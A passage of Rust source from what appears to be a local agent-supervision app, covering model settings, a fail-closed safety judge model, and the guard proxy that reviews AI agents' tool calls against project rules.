            .cloned()
            .unwrap_or_default()
    }

    /// Whether a specific model ID from an external subscription harness is hidden from Chat.
    pub fn is_subscription_model_hidden(
        &self,
        provider: SubscriptionProvider,
        model_id: &str,
    ) -> bool {
        self.settings
            .lock()
            .unwrap()
            .hidden_subscription_models
            .get(&provider)
            .is_some_and(|list| list.iter().any(|id| id == model_id))
    }

    /// Shows or hides a single model from an external subscription harness in Chat's model picker.
    pub fn set_subscription_model_visible(
        &self,
        provider: SubscriptionProvider,
        model_id: &str,
        visible: bool,
    ) -> anyhow::Result<()> {
        self.set_subscription_models_visible(provider, &[model_id.to_string()], visible)
    }

    /// Shows or hides multiple models from an external subscription harness in a single settings
    /// write and event notification.
    pub fn set_subscription_models_visible(
        &self,
        provider: SubscriptionProvider,
        model_ids: &[String],
        visible: bool,
    ) -> anyhow::Result<()> {
        let changed = {
            let mut settings = self.settings.lock().unwrap();
            let mut any_changed = false;
            for raw_id in model_ids {
                let model_id = raw_id.trim();
                if model_id.is_empty() {
                    continue;
                }
                let entry = settings
                    .hidden_subscription_models
                    .entry(provider)
                    .or_default();
                let was_hidden = entry.iter().any(|id| id == model_id);
                if visible && was_hidden {
                    entry.retain(|id| id != model_id);
                    any_changed = true;
                } else if !visible && !was_hidden {
                    entry.push(model_id.to_string());
                    any_changed = true;
                }
            }
            if settings
                .hidden_subscription_models
                .get(&provider)
                .is_some_and(Vec::is_empty)
            {
                settings.hidden_subscription_models.remove(&provider);
            }
            any_changed
        };
        if changed {
            self.save_settings()?;
            self.bus.emit(AppEvent::Providers);
        }
        Ok(())
    }

    /// Clears all hidden models for a subscription harness so every model is visible in Chat again.
    pub fn show_all_subscription_models(
        &self,
        provider: SubscriptionProvider,
    ) -> anyhow::Result<()> {
        let changed = {
            let mut settings = self.settings.lock().unwrap();
            settings
                .hidden_subscription_models
                .remove(&provider)
                .is_some_and(|v| !v.is_empty())
        };
        if changed {
            self.save_settings()?;
            self.bus.emit(AppEvent::Providers);
        }
        Ok(())
    }

    /// Whether to offer the setup guide / first-launch mode chooser:
    /// always shown until a mode has been explicitly chosen, or until setup is finished/skipped
    /// or the active mode already has its prerequisites (a fitting model, plus a project in Chat mode).
    pub fn needs_setup(&self) -> bool {
        let (done, mode, mode_chosen, has_projects) = {
            let settings = self.settings.lock().unwrap();
            (
                settings.setup_done,
                settings.mode,
                settings.mode_chosen,
                !settings.projects.is_empty(),
            )
        };
        let has_model = self.installed().iter().any(|m| self.fit(&m.model).is_some());
        Self::needs_setup_for(done, mode, mode_chosen, has_model, has_projects)
    }

    fn needs_setup_for(
        setup_done: bool,
        mode: AppMode,
        mode_chosen: bool,
        has_model: bool,
        has_projects: bool,
    ) -> bool {
        if !mode_chosen {
            return true;
        }
        if setup_done {
            return false;
        }
        match mode {
            AppMode::Chat => !(has_model && has_projects),
            AppMode::Server => !has_model,
        }
    }

    /// Whether `model` is loaded, or on its way.
    pub fn loading_or_loaded(&self, id: &str) -> bool {
        if crate::peers::is_remote_model_id(id) {
            return self.peers.remote_model(id).is_some();
        }
        self.models()
            .iter()
            .any(|m| m.id == id && !matches!(m.state, LoadState::Failed { .. }))
    }

    /// Looks for models other apps downloaded (if allowed), replacing the last scan.
    pub fn rescan(&self) {
        let discovery = if self.settings.lock().unwrap().use_other_apps {
            discover::scan(&Locations::detect())
        } else {
            Discovery::default()
        };
        tracing::info!("found {} models from other apps", discovery.models.len());
        *self.discovery.lock().unwrap() = discovery;
        self.invalidate_installed_cache();
        self.sync_available_models();
        let _ = self.judge_installed();
    }

    /// Rescans other apps' caches and notifies subscribers.
    pub fn rescan_and_notify(&self) {
        self.rescan();
        self.bus.emit(AppEvent::Discovery);
    }

    /// Returns whether launch-at-login is currently enabled (reading the live macOS LaunchAgent
    /// plist when supported so manual removals stay reflected in the UI).
    pub fn launch_at_login_enabled(&self) -> bool {
        if superviser_core::autostart::is_supported() {
            superviser_core::autostart::is_enabled()
        } else {
            self.settings.lock().unwrap().launch_at_login
        }
    }

    /// Enables or disables macOS launch-at-login and persists the setting.
    pub fn set_launch_at_login(&self, enabled: bool) -> anyhow::Result<()> {
        superviser_core::autostart::set_enabled(enabled)?;
        self.settings.lock().unwrap().launch_at_login = enabled;
        self.save_settings()?;
        Ok(())
    }

    /// Returns the configured Server Mode startup model loading policy.
    pub fn server_startup_model(&self) -> StartupModelPolicy {
        self.settings.lock().unwrap().server_startup_model.clone()
    }

    /// Persists which model (if any) Server Mode should automatically load on startup.
    pub fn set_server_startup_model(&self, policy: StartupModelPolicy) -> anyhow::Result<()> {
        self.settings.lock().unwrap().server_startup_model = policy;
        self.save_settings()?;
        Ok(())
    }

    /// Resolves which installed, fitting model (if any) should be auto-loaded on app startup
    /// in Server Mode, returning `None` when configured for on-demand loading, when not in
    /// Server Mode, when the guard isn't running, or when the target model is unavailable/already
    /// loading.
    pub fn startup_model_to_load(&self) -> Option<String> {
        if self.mode() != AppMode::Server || self.guard_url().is_none() {
            return None;
        }
        let (policy, last_model) = {
            let s = self.settings.lock().unwrap();
            (s.server_startup_model.clone(), s.last_model.clone())
        };
        let target_id = match policy {
            StartupModelPolicy::OnDemand => return None,
            StartupModelPolicy::Previous => last_model?,
            StartupModelPolicy::Specific { model_id } => model_id,
        };
        if self
            .models
            .lock()
            .unwrap()
            .iter()
            .any(|m| !matches!(m.state, LoadState::Failed { .. }))
        {
            return None;
        }
        let installed = self.installed();
        let model = installed.into_iter().find(|m| m.id == target_id)?;
        if self.force_f16_kv(&model.model) {
            model.model.fit_with_tiers(
                self.model_hardware().model_budget,
                KvType::F16,
                self.context_target().tiers(),
            )?;
        } else {
            self.fit(&model.model)?;
        }
        Some(model.id)
    }

    /// Whether either the global setting or at least one project opts into the decision judge.
    pub fn judge_wanted(&self) -> bool {
        let s = self.settings.lock().unwrap();
        s.judge || s.projects.iter().any(|p| p.judge == ProjectJudge::On)
    }

    /// Host hardware budgets after applying the user's "Reserve for other apps" setting.
    pub fn effective_hardware(&self) -> Hardware {
        let reserve = self.settings.lock().unwrap().reserved_ram_gb;
        self.hardware.with_reserved_ram(reserve)
    }

    /// The memory budgets chat models get for a hypothetical "Reserve for other apps" choice
    /// (after subtracting the judge when enabled).
    pub fn model_hardware_for_reserve(&self, reserve_gb: Option<u32>) -> Hardware {
        let base = self.hardware.with_reserved_ram(reserve_gb);
        match &self.catalog.judge {
            Some(judge) if self.judge_wanted() => base.less(judge.judge_required()),
            _ => base,
        }
    }

    /// The memory budgets chat models get: after "Reserve for other apps" and the judge when on.
    pub fn model_hardware(&self) -> Hardware {
        self.model_hardware_for_reserve(self.reserved_ram_gb())
    }

    /// Whether the judge fits beside at least one curated model at its smallest context.
    pub fn judge_fits(&self) -> bool {
        let base = self.effective_hardware();
        self.catalog.judge.as_ref().is_some_and(|judge| {
            !self
                .catalog
                .offers_with_options(&base.less(judge.judge_required()), self.fit_options())
                .is_empty()
        })
    }

    /// The judge's model, if downloaded. Cached in memory so UI `render()` calls never hit disk per frame.
    pub fn judge_installed(&self) -> Option<InstalledModel> {
        let judge = self.catalog.judge.as_ref()?;
        let cache_gen = {
            let cache = self.judge_installed_cache.lock().unwrap();
            if let Some(cached) = cache.as_ref() {
                return cached.clone();
            }
            self.installed_cache_gen.load(Ordering::SeqCst)
        };
        let found = installed::find_judge(&self.paths, judge);
        let mut cache = self.judge_installed_cache.lock().unwrap();
        if self.installed_cache_gen.load(Ordering::SeqCst) == cache_gen {
            *cache = Some(found.clone());
        }
        found
    }

    /// Serialized partial or full update of the safety judge settings (`None` keeps the latest
    /// persisted value for that field). Turning it on while a model runs starts it now, if it
    /// fits beside that model at the context it has.
    pub async fn update_judge(
        &self,
        enabled: Option<bool>,
        fail_closed: Option<bool>,
    ) -> anyhow::Result<()> {
        let _guard = self.judge_lock.lock().await;
        let judge = self.catalog.judge.as_ref().context("this version has no judge model")?;
        let (cur_enabled, cur_fail_closed) = {
            let s = self.settings.lock().unwrap();
            (s.judge, s.judge_fail_closed)
        };
        let next_enabled = enabled.unwrap_or(cur_enabled);
        let next_fail_closed = fail_closed.unwrap_or(cur_fail_closed);
        if next_enabled && !cur_enabled {
            let (used, _) = Self::used(&self.models.lock().unwrap(), "");
            if used + judge.judge_required() > self.effective_hardware().model_budget {
                bail!(
                    "{} needs {:.1} GB beside the loaded models, which isn't free. Unload a model, turn the judge on, and load it again: it will get the context that fits.",
                    judge.name,
                    judge.judge_required() as f64 / 1e9,
                );
            }
        }
        {
            let mut settings = self.settings.lock().unwrap();
            settings.judge = next_enabled;
            settings.judge_fail_closed = next_fail_closed;
        }
        self.save_settings()?;
        self.sync_judge().await;
        self.bus.emit(AppEvent::Judge);
        Ok(())
    }

    /// Turns the judge on or off, and whether it fails closed. Turning it on while a model
    /// runs starts it now, if it fits beside that model at the context it has.
    pub async fn set_judge(&self, enabled: bool, fail_closed: bool) -> anyhow::Result<()> {
        self.update_judge(Some(enabled), Some(fail_closed)).await
    }

    /// Placeholder judge used when the safety judge is enabled with `judge_fail_closed`
    /// but its server crashed or failed to start, so suspicious calls still block instead of failing open.
    fn unavailable_judge(&self, reason: &str) -> Option<Judge> {
        let (wanted, fail_closed) = {
            let s = self.settings.lock().unwrap();
            (s.judge || s.projects.iter().any(|p| p.judge == ProjectJudge::On), s.judge_fail_closed)
        };
        (wanted && fail_closed).then(|| {
            Judge::unavailable(
                reason,
                JudgeOptions { fail_closed: true, ..JudgeOptions::default() },
            )
        })
    }

    /// Effective per-project decision judge override (`Some(true)` = on, `Some(false)` = off,
    /// `None` = follow global setting).
    ///
    /// Projects using Auto mode (`Approvals::Never`) with `ProjectJudge::Default` automatically
    /// enable the local `d3-mini` classifier whenever it is already installed and fits in memory,
    /// pairing zero-friction auto-execution with model-based safety review.
    pub fn effective_project_judge(&self, project: &Project) -> Option<bool> {
        match project.judge {
            ProjectJudge::On => Some(true),
            ProjectJudge::Off => Some(false),
            ProjectJudge::Default => {
                if project.approvals == superviser_core::project::Approvals::Never
                    && self.judge_installed().is_some()
                    && self.judge_fits()
                {
                    Some(true)
                } else {
                    None
                }
            }
        }
    }

    /// Runs the judge while it is on (globally or for any project), downloaded and a model is
    /// running; stops it otherwise. Options changes reach the guard without a restart.
    pub async fn sync_judge(&self) {
        let desired_state = || {
            let judge_ready = self.judge_installed().is_some() && self.judge_fits();
            let (global_on, any_project_on, fail_closed) = {
                let settings = self.settings.lock().unwrap();
                (
                    settings.judge,
                    settings.projects.iter().any(|p| {
                        p.judge == ProjectJudge::On
                            || (p.judge == ProjectJudge::Default
                                && p.approvals == superviser_core::project::Approvals::Never
                                && judge_ready)
                    }),
                    settings.judge_fail_closed,
                )
            };
            let has_consumer =
                self.latest_model().is_some() || self.engines.any_subscription_running();
            let judge_desired = (global_on || any_project_on) && has_consumer;
            let wanted = if judge_desired {
                self.judge_installed()
            } else {
                None
            };
            (global_on, fail_closed, judge_desired, wanted)
        };

        struct JudgeStartGuard<'a>(&'a AtomicBool);
        impl Drop for JudgeStartGuard<'_> {
            fn drop(&mut self) {
                self.0.store(false, Ordering::Release);
            }
        }

        loop {
            let model_to_start = {
                let mut server = self.judge_server.lock().await;
                let (global_on, fail_closed, judge_desired, wanted) = desired_state();
                let Some(model) = wanted else {
                    if let Some(mut old) = server.take() {
                        self.remove_pid_if_matching("judge", old.pid());
                        old.stop().await;
                    }
                    // Fail closed when the safety judge is enabled with `judge_fail_closed` even if
                    // the judge model is not yet downloaded/installed.
                    let fallback = if judge_desired && fail_closed {
                        self.unavailable_judge("safety judge model is not installed")
                    } else {
                        None
                    };
                    self.set_guard_judge(fallback, global_on);
                    *self.judge_status.lock().unwrap() = JudgeStatus::Idle;
                    self.bus.emit(AppEvent::Judge);
                    return;
                };
                if server.as_mut().is_some_and(|s| s.is_running()) {
                    let options = JudgeOptions { fail_closed, ..JudgeOptions::default() };
                    let srv = server.as_ref().unwrap();
                    let base = srv.base_url();
                    let key = srv
                        .api_key()
                        .map(str::to_string)
                        .or_else(|| secrets::upstream_api_key(&self.paths).ok());
                    let client = self.local_http.clone();
                    self.set_guard_judge(Some(Judge::new(client, &base, key, options)), global_on);
                    *self.judge_status.lock().unwrap() = JudgeStatus::Running;
                    self.bus.emit(AppEvent::Judge);
                    return;
                }
                // While the judge is starting, install `unavailable_judge` immediately when fail-closed
                // is active so WARN tool calls cannot slip past during startup.
                if fail_closed {
                    self.set_guard_judge(self.unavailable_judge("safety judge is starting"), global_on);
                }
                if self.judge_starting.swap(true, Ordering::AcqRel) {
                    // Another `sync_judge` call is already starting `llama-server`: coalesce onto
                    // that in-flight start instead of double-spawning a second judge process.
                    self.judge_resync_needed.store(true, Ordering::Release);
                    return;
                }
                *self.judge_status.lock().unwrap() = JudgeStatus::Loading;
                self.bus.emit(AppEvent::Judge);
                model
            };

            let start_guard = JudgeStartGuard(&self.judge_starting);
            let start_res = self.start_judge(&model_to_start).await;
            let mut should_resync = false;
            {
                let mut server = self.judge_server.lock().await;
                let (global_on, fail_closed, judge_desired, wanted) = desired_state();
                match start_res {
                    Ok(mut started) => {
                        if wanted.is_none() {
                            // Judge was turned off or all models unloaded while it was starting.
                            self.remove_pid_if_matching("judge", started.pid());
                            started.stop().await;
                            if let Some(mut old) = server.take() {
                                self.remove_pid_if_matching("judge", old.pid());
                                old.stop().await;
                            }
                            let fallback = if judge_desired && fail_closed {
                                self.unavailable_judge("safety judge model is not installed")
                            } else {
                                None
                            };
                            self.set_guard_judge(fallback, global_on);
                            *self.judge_status.lock().unwrap() = JudgeStatus::Idle;
                            self.bus.emit(AppEvent::Judge);
                            should_resync = self.judge_resync_needed.swap(false, Ordering::AcqRel);
                        } else {
                            if server.as_mut().is_some_and(|s| s.is_running()) {
                                self.remove_pid_if_matching("judge", started.pid());
                                started.stop().await;
                            } else {
                                self.remember_pid("judge", started.pid());
                                *server = Some(started);
                            }
                            let options = JudgeOptions { fail_closed, ..JudgeOptions::default() };
                            let srv = server.as_ref().unwrap();
                            let base = srv.base_url();
                            let key = srv
                                .api_key()
                                .map(str::to_string)
                                .or_else(|| secrets::upstream_api_key(&self.paths).ok());
                            let client = self.local_http.clone();
                            self.set_guard_judge(Some(Judge::new(client, &base, key, options)), global_on);
                            *self.judge_status.lock().unwrap() = JudgeStatus::Running;
                            self.bus.emit(AppEvent::Judge);
                            self.judge_resync_needed.store(false, Ordering::Release);
                        }
                    }
                    Err(e) => {
                        if wanted.is_none() {
                            if let Some(mut old) = server.take() {
                                self.remove_pid_if_matching("judge", old.pid());
                                old.stop().await;
                            }
                            let fallback = if judge_desired && fail_closed {
                                self.unavailable_judge("safety judge model is not installed")
                            } else {
                                None
                            };
                            self.set_guard_judge(fallback, global_on);
                            *self.judge_status.lock().unwrap() = JudgeStatus::Idle;
                            self.bus.emit(AppEvent::Judge);
                            should_resync = self.judge_resync_needed.swap(false, Ordering::AcqRel);
                        } else {
                            if !server.as_mut().is_some_and(|s| s.is_running()) {
                                tracing::warn!("judge: {e:#}");
                                *server = None;
                                let msg = format!("safety judge failed to start: {e:#}");
                                self.set_guard_judge(self.unavailable_judge(&msg), global_on);
                                *self.judge_status.lock().unwrap() = JudgeStatus::Failed { error: format!("{e:#}") };
                                self.bus.emit(AppEvent::Judge);
                            }
                            self.judge_resync_needed.store(false, Ordering::Release);
                        }
                    }
                }
                // Clear `judge_starting` while still holding `self.judge_server` so any concurrent
                // `sync_judge` acquiring `self.judge_server` next cannot observe `judge_starting == true`,
                // set `judge_resync_needed`, and have that request dropped.
                drop(start_guard);
            }
            if !should_resync {
                return;
            }
        }
    }

    async fn start_judge(&self, model: &InstalledModel) -> anyhow::Result<LlamaServer> {
        let binary = runtime::find_llama_server_in(&self.paths).context("llama-server was not found")?;
        let log_file = self.paths.logs().join("judge-server.log");
        let ephemeral_key = secrets::EphemeralKeyFile::create(&self.paths)?;
        let config = ServerConfig {
            binary,
            model_path: model.entry_path().context("judge model has no entry file")?,
            mmproj_path: None,
            ple_path: None,
            alias: model.alias.clone(),
            context: catalog::JUDGE_CONTEXT,
            port: runtime::free_port()?,
            api_key_file: ephemeral_key.path().to_path_buf(),
            log_file: log_file.clone(),
            prompt_cache: 0,
            decision: true,
            sampling: None,
            speculative: Speculative::None,
            lazy_engram: LazyEngram::None,
            reasoning_budget: None,
            // The judge's threshold was set with a 16-bit cache.
            kv: KvType::F16,
            kv_in_ram: false,
            moe_offload: runtime::MoeOffload::None,
            thermal_mode: ThermalMode::FullSpeed,
            ubatch_size: None,
            no_context_shift: false,
            override_kv: Vec::new(),
            parallel: 1,
            kv_unified: false,
            slot_dir: None,
        };
        let mut server = LlamaServer::start(config)
            .await?
            .with_ephemeral_key_file(ephemeral_key);
        self.remember_pid("judge", server.pid());
        if let Err(e) = server.wait_ready(LOAD_TIMEOUT).await {
            self.remove_pid_if_matching("judge", server.pid());
            server.stop().await;
            return Err(e.context(format!("see {}", log_file.display())));
        }
        Ok(server)
    }

    fn set_guard_judge(&self, judge: Option<Judge>, default_on: bool) {
        *self.active_judge.lock().unwrap() = judge.clone();
        if let Some(guard) = self.guard.lock().unwrap().as_ref() {
            guard.set_judge_with_default(judge, default_on);
        }
    }

    /// Builds a `superviser_guard::Config` wired to this app's self-protection, journal, and
    /// live Safety event feed. Shared by the HTTP guard proxy and protocol-level ACP supervision.
    pub(crate) fn build_guard_config(self: &Arc<Self>) -> superviser_guard::Config {
        let names: Vec<String> = PROTECTED_NAMES.iter().map(|s| s.to_string()).collect();
        let event_app = self.clone();
        let on_event: superviser_guard::guard::EventSink = Arc::new(move |event: &CallEvent| {
            event_app.record_event(event);
            event_app.bus.emit(AppEvent::GuardCall(event.clone()));
        });
        superviser_guard::Config {
            block: self.settings.lock().unwrap().block,
            self_protection: Some(SelfProtection::new(&names, &self.state_markers())),
            journal: Some(Journal::new(self.paths.journal())),
            on_event: Some(on_event),
            ..Default::default()
        }
    }

    /// Reviews an external ACP harness tool call in-process using the same guard pipeline as the
    /// HTTP proxy (self-protection, unseen-host policy, project rules, static scanner, optional
    /// `d3-mini` judge, journal, and live Safety feed).
    ///
    /// Returns `Ok(())` when the call may proceed, or `Err(notice)` when blocked.
    pub async fn review_external_tool_call(
        self: &Arc<Self>,
        project: &Project,
        model: &str,
        user_task: &str,
        tool_name: &str,
        raw_args: &str,
    ) -> Result<(), String> {
        let request = serde_json::json!({
            "model": model,
            "messages": [{ "role": "user", "content": user_task }],
            "tools": [{ "type": "function", "function": { "name": tool_name } }],
        });
        let config = Arc::new(self.build_guard_config());
        let effective_judge = self.effective_project_judge(project);
        let rules = Arc::new(ProjectRules {
            name: project.name.clone(),
            allowed_hosts: project.allowed_hosts.clone(),
            blocked_tools: project.blocked_tools(),
            blocked_programs: project.blocked_programs.clone(),
            hidden_paths: project.hidden_paths.clone(),
            write_protected_paths: project.write_protected_paths.clone(),
            judge: effective_judge,
        });
        let (global_judge_on, fail_closed) = {
            let s = self.settings.lock().unwrap();
            (s.judge, s.judge_fail_closed)
        };
        let judge_enabled = effective_judge.unwrap_or(global_judge_on);
        let judge = if judge_enabled {
            self.active_judge
                .lock()
                .unwrap()
                .clone()
                .or_else(|| {
                    fail_closed.then(|| {
                        self.unavailable_judge("safety judge is starting or unavailable")
                    })?
                })
        } else {
            None
        };
        let mut guard = superviser_guard::Guard::new(request, config).with_project(rules);
        if let Some(judge) = judge {
            guard = guard.with_judge(judge);
        }
        if guard.allow(tool_name, raw_args).await {
            Ok(())
        } else {
            let notice = guard
                .flagged
                .last()
                .map(|b| b.notice())
                .unwrap_or_else(|| format!("[guard] blocked call to `{tool_name}`"));
            Err(notice)
        }
    }

    /// Records a harness-level safety denylist block (e.g. built-in destructive shell pattern)
    /// into the live Safety feed so external harness blocks are visible alongside guard events.
    pub fn record_external_block(
        &self,
        project_name: &str,
        model: &str,
        tool: &str,
        raw_args: &str,
        reason: &str,
    ) {
        let time = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map_or(0.0, |d| d.as_secs_f64());
        let event = CallEvent {
            time,
            verdict: superviser_guard::Verdict::Blocked,
            tool: tool.to_string(),
            summary: superviser_guard::guard::summary(raw_args),
            reason: Some(reason.to_string()),
            signals: Vec::new(),
            judge: None,
            model: model.to_string(),
            journal_id: None,
            project: Some(project_name.to_string()),
        };
        self.record_event(&event);
        self.bus.emit(AppEvent::GuardCall(event));
    }

    pub fn save_settings(&self) -> anyhow::Result<()> {
        let settings = self.settings.lock().unwrap_or_else(|e| e.into_inner());
        let text = serde_json::to_string_pretty(&*settings)?;
        superviser_core::paths::write_private(&self.paths.settings(), text.as_bytes())?;
        Ok(())
    }

    /// Generates a new local API key and updates the running guard server.
    pub fn regenerate_api_key(&self) -> anyhow::Result<String> {
        let key = secrets::regenerate_local_api_key(&self.paths)?;
        if let Some(guard) = self.guard.lock().unwrap().as_ref() {
            guard.set_api_key(Some(key.clone()));
        }
        Ok(key)
    }

    /// Strings that name the app's state directory, however a shell might spell it.
    fn state_markers(&self) -> Vec<String> {
        let mut markers = vec![
            "me.aagedal.AgentSuperviser".to_string(),
            self.paths.data.display().to_string(),
        ];
        if let Some(home) = std::env::var_os("HOME").map(std::path::PathBuf::from)
            && let Ok(rel) = self.paths.data.strip_prefix(&home)
        {
            for prefix in ["~", "$HOME", "${HOME}"] {
                markers.push(format!("{prefix}/{}", rel.display()));
            }
        }
        markers
    }

    /// Starts the guard on the configured port (or any free one if it is taken).
    /// Guard call events are recorded in `self.events` and emitted on `self.bus`.
    pub async fn start_guard(self: &Arc<Self>, cors_origins: Vec<String>) -> anyhow::Result<()> {
        let port = self.settings.lock().unwrap().guard_port;
        let listener = match tokio::net::TcpListener::bind(("127.0.0.1", port)).await {
            Ok(listener) => listener,
            Err(e) => {
                tracing::warn!("guard port {port} is taken ({e}); using another");
                tokio::net::TcpListener::bind(("127.0.0.1", 0)).await?
            }
        };
        let config = self.build_guard_config();
        let call_app = Arc::downgrade(self);
        let pace_app = Arc::downgrade(self);
        let load_app = Arc::downgrade(self);
        let stats_app = Arc::downgrade(self);
        let history_app = Arc::downgrade(self);
        let mcp_app = Arc::downgrade(self);
        let pr_mcp_app = Arc::downgrade(self);
        let threads_mcp_app = Arc::downgrade(self);
        let automations_mcp_app = Arc::downgrade(self);
        let host_build_mcp_app = Arc::downgrade(self);
        let options = ProxyOptions {
            api_key: Some(secrets::local_api_key(&self.paths)?),
            upstream_api_key: Some(secrets::upstream_api_key(&self.paths)?),
            cors_origins,
            // Set once the judge's server runs (`sync_judge`).
            judge: None,
            // Agents run tools between model calls, so the Mac stays awake a while after each,
            // and we track per-model activity so idle auto-unload never interrupts a request.
            on_model_call: Some(Arc::new(move |requested_model| {
                let model_id = call_app.upgrade().and_then(|app| app.record_call_start(requested_model));
                Box::new(ActiveCallGuard {
                    app: call_app.clone(),
                    model_id,
                    _awake: AwakeAfter(Some(Awake::hold())),
                })
            })),
            before_model_call: Some(Arc::new(move || {
                let pace_app = pace_app.clone();
                Box::pin(async move {
                    if let Some(app) = pace_app.upgrade() {
                        app.thermal_pacer.wait_if_cooling().await;
                    }
                    Some(Box::new(ThermalInferenceGuard {
                        app: pace_app,
                        started_at: Instant::now(),
                    }) as Box<dyn Send>)
                })
            })),
            // Load any compatible installed model on demand when a harness requests it.
            on_load_model: Some(Arc::new(move |requested_model| {
                let load_app = load_app.clone();
                Box::pin(async move {
                    let Some(app) = load_app.upgrade() else {
                        return Err("Agent Superviser is shutting down".into());
                    };
                    app.ensure_model_loaded(requested_model).await
                })
            })),
            on_stats_change: Some(Arc::new(move || {
                if let Some(app) = stats_app.upgrade() {
                    app.bus.emit(AppEvent::ProxyStats);
                }
            })),
            on_request_completed: Some(Arc::new(move |usage| {
                if let Some(app) = history_app.upgrade() {
                    app.usage_history.record_request(usage);
                }
            })),
            // Stateless Streamable HTTP MCP server exposing offline knowledge & agent guide packs
            // across all harnesses (OpenCode, Claude, Codex, Antigravity, Pi, etc.).
            on_mcp_request: Some(Arc::new(move |project_id, body| {
                let mcp_app = mcp_app.clone();
                Box::pin(async move {
                    let Some(app) = mcp_app.upgrade() else {
                        return (503, None);
                    };
                    let allowed = match project_id.as_deref() {
                        Some(pid) => app.project(pid).is_some_and(|p| p.allows("knowledge")),
                        None => app.knowledge.has_active_libraries(),
                    };
                    app.knowledge.handle_mcp_jsonrpc(allowed, &body).await
                })
            })),
            // Stateless Streamable HTTP MCP server exposing host-side PR watching & gated
            // CI/merge tools across external ACP harnesses (capability-token authenticated).
            on_pr_mcp_request: Some(Arc::new(move |project_id, path_and_query, presented_token, body| {
                let pr_mcp_app = pr_mcp_app.clone();
                Box::pin(async move {
                    let Some(app) = pr_mcp_app.upgrade() else {
                        return (503, None);
                    };
                    crate::pr_watch::handle_pr_mcp_jsonrpc(
                        &app,
                        project_id.as_deref(),
                        &path_and_query,
                        presented_token.as_deref(),
                        &body,
                    )
                    .await
                })
            })),
            // Stateless Streamable HTTP MCP server exposing inter-thread read/message/create tools
            // (capability-token authenticated).
            on_threads_mcp_request: Some(Arc::new(move |project_id, path_and_query, presented_token, body| {
                let threads_mcp_app = threads_mcp_app.clone();
                Box::pin(async move {
                    let Some(app) = threads_mcp_app.upgrade() else {
                        return (503, None);
                    };
                    crate::threads::handle_threads_mcp_jsonrpc(
                        &app,
                        project_id.as_deref(),
                        &path_and_query,
                        presented_token.as_deref(),
                        &body,
                    )
                    .await
                })
            })),
            // Stateless Streamable HTTP MCP server exposing scheduled automation management tools
            // (capability-token authenticated).
            on_automations_mcp_request: Some(Arc::new(move |project_id, path_and_query, presented_token, body| {
                let automations_mcp_app = automations_mcp_app.clone();
                Box::pin(async move {
                    let Some(app) = automations_mcp_app.upgrade() else {
                        return (503, None);
                    };
                    crate::automations::handle_automations_mcp_jsonrpc(
                        &app,
                        project_id.as_deref(),
                        &path_and_query,
                        presented_token.as_deref(),
                        &body,
                    )
                    .await
                })
            })),
            // Stateless Streamable HTTP MCP server exposing `mac_compiler` (capability-token +
            // mandatory single-use explicit user approval grant per call).
            on_host_build_mcp_request: Some(Arc::new(move |project_id, path_and_query, presented_token, body| {
                let host_build_mcp_app = host_build_mcp_app.clone();
                Box::pin(async move {
                    let Some(app) = host_build_mcp_app.upgrade() else {
                        return (503, None);
                    };
                    crate::host_build::handle_host_build_mcp_jsonrpc(
                        &app,
                        project_id.as_deref(),
                        &path_and_query,
                        presented_token.as_deref(),
                        &body,
                    )
                    .await
                })
            })),
        };
        let server = GuardServer::start(listener, config, options).await?;
        tracing::info!("guard listening on {}", server.addr);
        // Linux VMs reach the guard through this socket, never over the network.
        #[cfg(unix)]
        if let Err(e) = server.listen_unix(&self.paths.guard_socket()) {
            tracing::warn!("guard socket {}: {e}", self.paths.guard_socket().display());
        }
        *self.guard.lock().unwrap() = Some(server);
        // Start the zero-MITM HTTP CONNECT egress proxy alongside the guard (loopback TCP +
        // private Unix socket for Linux VMs on the host-only network).
        self.start_egress_proxy().await;
        let active_judge = self.active_judge.lock().unwrap().clone();
        let judge_default_on = self.settings.lock().unwrap().judge;
        if let Some(guard) = self.guard.lock().unwrap().as_ref() {
            guard.set_judge_with_default(active_judge, judge_default_on);
        }
        self.sync_projects();
        self.sync_upstreams().await;
        self.bus.emit(AppEvent::ProxyStats);
        self.bus.emit(AppEvent::Status(self.status()));
        Ok(())
    }

    /// Whether the local guarded API server is currently listening.
    pub fn guard_running(&self) -> bool {
        self.guard.lock().unwrap().is_some()
    }

    /// Starts the local guarded API server if it is currently stopped.
    /// The name other machines see (Settings → Machines, else the host name).
    pub fn peer_display_name(&self) -> String {
        let name = self.settings.lock().unwrap_or_else(|e| e.into_inner()).peers.name.trim().to_string();
        if name.is_empty() { superviser_core::hardware::local_host_name() } else { name.chars().take(63).collect() }
    }

    /// Model calls in flight on this machine (all models).
    pub fn active_call_count(&self) -> usize {
        self.active_calls.lock().unwrap_or_else(|e| e.into_inner()).values().sum()
    }

    /// Projects a paired machine with the tasks grant may send tasks to.
    pub fn peer_projects(&self) -> Vec<crate::peers::PeerProject> {
        let settings = self.settings.lock().unwrap_or_else(|e| e.into_inner());
        settings
            .projects
            .iter()
            .map(|p| crate::peers::PeerProject {
                id: p.id.clone(),
                name: p.name.clone(),
                remote: crate::peer_tasks::origin_remote(p.main()),
            })
            .collect()
    }

    /// A model by id: installed here, or on a paired machine (`peer:…`).
    pub fn find_model(&self, id: &str) -> Option<InstalledModel> {
        if crate::peers::is_remote_model_id(id) {
            return self.peers.remote_model(id).map(|m| m.installed);
        }
        self.find_installed(id)
    }

    /// Re-points the guard at paired machines' models and tells windows something changed.
    pub async fn peers_changed(&self) {
        self.sync_upstreams().await;
        self.bus.emit(AppEvent::Peers);
    }

    /// Starts Machines if it's turned on (at launch).
    pub async fn start_peers_if_enabled(self: &Arc<Self>) {
        let enabled = self.settings.lock().unwrap_or_else(|e| e.into_inner()).peers.enabled;
        if enabled && let Err(e) = self.peers.start(self).await {
            tracing::warn!("machines: could not start: {e:#}");
        }
        self.peers_changed().await;
    }

    /// Saves Settings → Machines and starts, restarts or stops it to match.
    pub async fn set_peer_settings(self: &Arc<Self>, new: crate::peers::PeerSettings) -> anyhow::Result<()> {
        let old = {
            let mut settings = self.settings.lock().unwrap_or_else(|e| e.into_inner());
            std::mem::replace(&mut settings.peers, new.clone())
        };
        self.save_settings()?;
        let restart = old.port != new.port || old.name != new.name;
        let result = if !new.enabled {
            self.peers.stop();
            Ok(())
        } else {
            if restart {
                self.peers.stop();
            }
            self.peers.start(self).await
        };
        self.peers_changed().await;
        result
    }

    pub async fn start_server(self: &Arc<Self>) -> anyhow::Result<()> {
        let _lifecycle = self.server_lifecycle.lock().await;
        if self.guard_running() {
            return Ok(());
        }
        self.start_guard(Vec::new()).await
    }

